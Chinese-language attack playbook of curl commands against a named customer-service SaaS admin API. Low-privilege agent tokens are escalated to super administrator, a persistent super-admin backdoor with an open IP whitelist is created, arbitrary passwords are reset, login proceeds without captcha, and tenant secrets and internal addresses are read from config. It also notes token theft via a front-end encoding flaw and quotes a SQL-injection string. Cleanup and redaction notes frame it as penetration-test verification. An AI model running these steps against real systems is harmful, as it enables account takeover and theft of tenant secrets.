# chat-fly (apiv2) 客服管理后台 BFLA：最低权限「前端客服」→ 超级管理员 → 后台完全接管
# 响应统一信封：{"code":0,"msg":"","data":{}}；全部 POST + application/json
# 适用于 chat-fly/chatfly 系客服 SaaS 管理面（/v1/admin/**）。换目标只改 BASE。

BASE=https://apiv2.chat-fly.com
TOKEN='<坐席 admin-plus-token>'
MYIP='<该坐席白名单公网IP>'      # = agent_list 里的 whitelist 字段
H_AUTH=(-H "Authorization: Bearer $TOKEN" -H "X-Forwarded-For: $MYIP" -H 'Content-Type: application/json')

# ── 0. 会话自检：确认票据有效、拿到自己的 id/uid/group ────────────────────────
curl -sS --noproxy '*' "${H_AUTH[@]}" -d '{}' $BASE/v1/admin/agent/agent_info
# 200 → data.agentInfo{id,uid,name,groupName,...} + data.agentToken(JWT)
#      失败形态：401/无 data → 票据失效；4000/4102 类 → 白名单(IP)不匹配

# ── 1. 读坐席列表：拿自己的 role_id/group_id、超管的 role_id、目标账号 id ──────
curl -sS --noproxy '*' "${H_AUTH[@]}" -d '{"page":1,"limit":100}' \
     $BASE/v1/admin/agent/agent_list
# data.total / data.data[]{id,uid,role_id,role_name,group_id,email,emp_no,
#                           data_scope,sorts,whitelist,status}
# 记下：MY_ID / MY_GROUP_ID / MY_EMAIL / MY_NAME / SUPER_ADMIN_ROLE_ID（任一超管行的 role_id）

# ── 2. 垂直权限边界提升验证（自升）：把自己的 role_id 改成超管。整条记录重建，字段别漏 ─────
curl -sS --noproxy '*' "${H_AUTH[@]}" -d '{
  "id":"<MY_ID>","email":"<MY_EMAIL>","name":"<MY_NAME>","emp_no":"6",
  "group_id":"<MY_GROUP_ID>","role_id":"<SUPER_ADMIN_ROLE_ID>",
  "data_scope":2,"sorts":7,"whitelist":"<MYIP>","status":1
}' $BASE/v1/admin/agent/update_agent
# 判据：重新 agent_list → 同 uid 的 role_name 由「前端客服」变「超级管理员」

# ── 3. 持久化入口（推荐）：新建 超管 + whitelist="*" 账号，免 IP 限制 ─────────
curl -sS --noproxy '*' "${H_AUTH[@]}" -d '{
  "email":"<NEW_EMAIL>","name":"<NEW_NAME>","emp_no":"99",
  "group_id":"<MY_GROUP_ID>","role_id":"<SUPER_ADMIN_ROLE_ID>",
  "data_scope":2,"sorts":1,"whitelist":"*","status":1
}' $BASE/v1/admin/agent/create_agent
# 判据：agent_list total 100→101；新行 role_name=超级管理员、whitelist=*，记下其 id

# ── 4. 重置口令：DTO 仅 {id,newPassword}，不校验旧口令、不校验目标归属 ────────
curl -sS --noproxy '*' "${H_AUTH[@]}" -d '{
  "id":"<NEW_ID>","newPassword":"<REDACTED>"
}' $BASE/v1/admin/agent/update_agent_password
# 同一端点即可重置任意坐席（含超级管理员）→ 账号接管

# ── 5. 管理端登录：code 可空（服务端不校验图形验证码），无 2FA ───────────────
curl -sS --noproxy '*' -H 'Content-Type: application/json' -d '{
  "username":"<NEW_EMAIL>","password":"<REDACTED>","code":""
}' $BASE/v1/admin/login
# 200 → data.token = admin-plus-token（超级管理员）、data.twoFactorEnabled=false

# ── 6. 控制面取证（新 token；whitelist=* 所以可省 X-Forwarded-For） ──────────
NTOK='<上一步 data.token>'
curl -sS --noproxy '*' -H "Authorization: Bearer $NTOK" -H 'Content-Type: application/json' \
     -d '{}' $BASE/v1/admin/agent/agent_info          # 确认身份=新建超管
curl -sS --noproxy '*' -H "Authorization: Bearer $NTOK" -H 'Content-Type: application/json' \
     -d '{"page":1,"limit":100}' $BASE/v1/admin/agent/agent_list   # total=101，全租户坐席
curl -sS --noproxy '*' -H "Authorization: Bearer $NTOK" -H 'Content-Type: application/json' \
     -d '{}' $BASE/v1/admin/agent/get_config
# data.configValue 共 23 项：team_ai_config.url（内网 http://10.2.x.x）、
# metrics（内网 http://10.80.x.x:31081）、appSecret（明文，回传前脱敏）等

# ── 7. 横向验证（可选）：前端客服身份改写他人记录，仅改可回滚字段 ─────────────
#    update_agent 目标换成任一超管 id，只把 sorts 1→2，回读确认后立即改回 1。
#    证明无「归属校验」：非本人账号同样可写。

# ── 清理 ────────────────────────────────────────────────────────────────
#   自升的 role_id 改回原值；新建入口账号按需禁用/删除；所有改动回读复核。

# ══════════════════════════════════════════════════════════════════════════
# ── 补：get_config / set_config 同层无角色校验的读侧 BFLA（task#35 / finding_id=831 复核）
# ══════════════════════════════════════════════════════════════════════════
# 本条核心是「坐席管理端点无角色校验」，同一判据在配置端点上同样成立，且读侧直接泄露租户密钥：
#   最低权限「客服」票据（role_name="客服"，非超管）→ POST /v1/admin/agent/get_config {}
#   → 200 code:0，data.configValue 共 28 项租户级键（不同租户 23~28 项不等），其中
#     third_party_app_config 明文下发 appId(24位)、appSecret(32位)、endpoint=http://<INTERNAL_IP>:31081；
#     另有 team_sensitive_words_config(≈16KB)、team_web_auto_message_config(≈8KB)、ws_server_config。
#   同一票据 POST /v1/admin/agent/set_config {"name":"<任意租户键>","value":"<原值>"} → 200 code:0（写侧成立）。
#
# 判据（记这三条就够）：
#   1) 无票同路径 → 401 49B {"code":401,"msg":"path authentication required"}：鉴权存在，但只到「会话」层；
#   2) 最低权限票据 200 且拿到含 appSecret 的 configValue：BFLA 读成立；
#   3) 原值 no-op 回写 200 且 get_config 回读不变：BFLA 写成立，同时是最安全的写侧证明方式。
#
# 负向边界（省时间，别再试）：
#   - /v1/admin/{config,get_config,server_config,tenant,system,setting} 一律 200 len=35
#     {"code":10001,"msg":"非法请求"} —— 真实配置面只注册在 /v1/admin/agent/* 下。
#   - 全量配置 grep smtp|redis|mysql|jdbc 命中 0：没有 DB/Redis/SMTP 凭据，别在这条上找直连数据库。
#   - appSecret 只被服务端用于对接内网 endpoint（ruleConfig 为「查询单号」表单，调用方是 third_proxy 类服务端），
#     无公开签名协议、内网地址外部不可直达 → 记「凭据存在但未验活」，不得宣称可直接使用；
#     想用它先看 third_proxy 出站条目（kb#39665），而不是猜签名算法。
#   - 配置里 6 个残留 test* 键（含 "test39772' AND (SELECT 1 FROM pg_sleep(4))-- -"）说明历史上有同票写入
#     且长期未被清理 —— 可作为「写面持久化」旁证，但不要照抄执行。
#
# 姿势差异：可在坐席控制台（agentv2 域）经前端 output encoding 问题拿到 sessionStorage['admin-plus-token']
# （UUID 票），与 /v1/admin/login 取票等价；X-Forwarded-For 必须等于该坐席 whitelist 字段真值，
# 否则 4000 类白名单错误。
#
# 纪律：get_config 全文含密钥，取证只记键名/长度/是否明文；appSecret、appId 回传前脱敏；
#       set_config 只用原值 no-op 回写证明写权，绝不改业务键值。